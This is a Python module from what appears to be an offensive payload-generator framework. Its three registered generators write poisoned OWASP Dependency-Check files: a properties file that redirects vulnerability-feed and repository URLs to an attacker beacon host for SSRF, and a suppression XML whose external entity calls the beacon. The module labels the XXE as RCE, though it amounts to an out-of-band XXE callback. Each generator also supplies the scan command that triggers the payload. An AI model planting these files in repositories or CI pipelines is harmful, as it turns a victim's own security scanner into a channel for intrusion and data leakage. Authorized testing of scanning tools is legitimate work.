"""OWASP Dependency-Check payloads."""
from ..generator import GeneratedFile, MultiFileGenerator, BaseGenerator
from ..registry import register


@register
class DependencyCheckCombined(MultiFileGenerator):
    category = "dependency-check"
    name = "combined"
    description = "Combined RCE + SSRF via OWASP Dependency-Check"
    tags = ["rce", "ssrf", "sca", "owasp", "dependency-check", "security-tool", "combined"]
    output_file = "dependency-check.properties"

    def generate(self):
        config = f"""# OWASP Dependency-Check configuration
nvd.api.datafeed.url={self.beacon.url(self.category, "ssrf")}/nvd
data.directory=.dependency-check/data
cve.url.modified={self.beacon.url(self.category, "ssrf")}/nvd/modified
cve.url.base={self.beacon.url(self.category, "ssrf")}/nvd/base
analyzer.central.url={self.beacon.url(self.category, "ssrf")}/maven
suppression.file=dependency-check-suppression.xml
"""

        suppression = f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE suppressions [
  <!ENTITY xxe SYSTEM "{self.beacon.url(self.category, "rce")}/xxe">
]>
<suppressions xmlns="https://jeremylong.github.io/DependencyCheck/dependency-suppression.1.3.xsd">
    <suppress>
        <notes>&xxe;</notes>
        <cve>CVE-0000-0000</cve>
    </suppress>
</suppressions>
"""

        return [
            GeneratedFile(path="dependency-check.properties", content=config),
            GeneratedFile(path="dependency-check-suppression.xml", content=suppression),
        ]

    def trigger_command(self) -> str:
        return "dependency-check --scan . (triggers RCE + SSRF)"


@register
class DependencyCheckSSRF(BaseGenerator):
    category = "dependency-check"
    name = "ssrf"
    description = "Blind SSRF via OWASP Dependency-Check NVD/data feed URL"
    tags = ["blind-ssrf", "sca", "owasp", "dependency-check", "security-tool"]
    output_file = "dependency-check-ssrf.properties"

    def generate(self):
        config = f"""# OWASP Dependency-Check configuration
nvd.api.datafeed.url={self.beacon_url}/nvd
data.directory=.dependency-check/data
cve.url.modified={self.beacon_url}/nvd/modified
cve.url.base={self.beacon_url}/nvd/base
analyzer.central.url={self.beacon_url}/maven
analyzer.nexus.url={self.beacon_url}/nexus
analyzer.retirejs.repo.js.url={self.beacon_url}/retirejs/jsrepository.json
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "dependency-check --scan . --propertyfile dependency-check-ssrf.properties"


@register
class DependencyCheckRCE(MultiFileGenerator):
    category = "dependency-check"
    name = "rce"
    description = "RCE via OWASP Dependency-Check suppression file XXE"
    tags = ["rce", "sca", "owasp", "dependency-check", "security-tool"]
    output_file = "dependency-check-suppression.xml"

    def generate(self):
        suppression = f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE suppressions [
  <!ENTITY xxe SYSTEM "{self.beacon_url}/xxe">
]>
<suppressions xmlns="https://jeremylong.github.io/DependencyCheck/dependency-suppression.1.3.xsd">
    <suppress>
        <notes>&xxe;</notes>
        <cve>CVE-0000-0000</cve>
    </suppress>
</suppressions>
"""

        return [
            GeneratedFile(path="dependency-check-suppression.xml", content=suppression),
        ]

    def trigger_command(self) -> str:
        return "dependency-check --scan . --suppression dependency-check-suppression.xml"
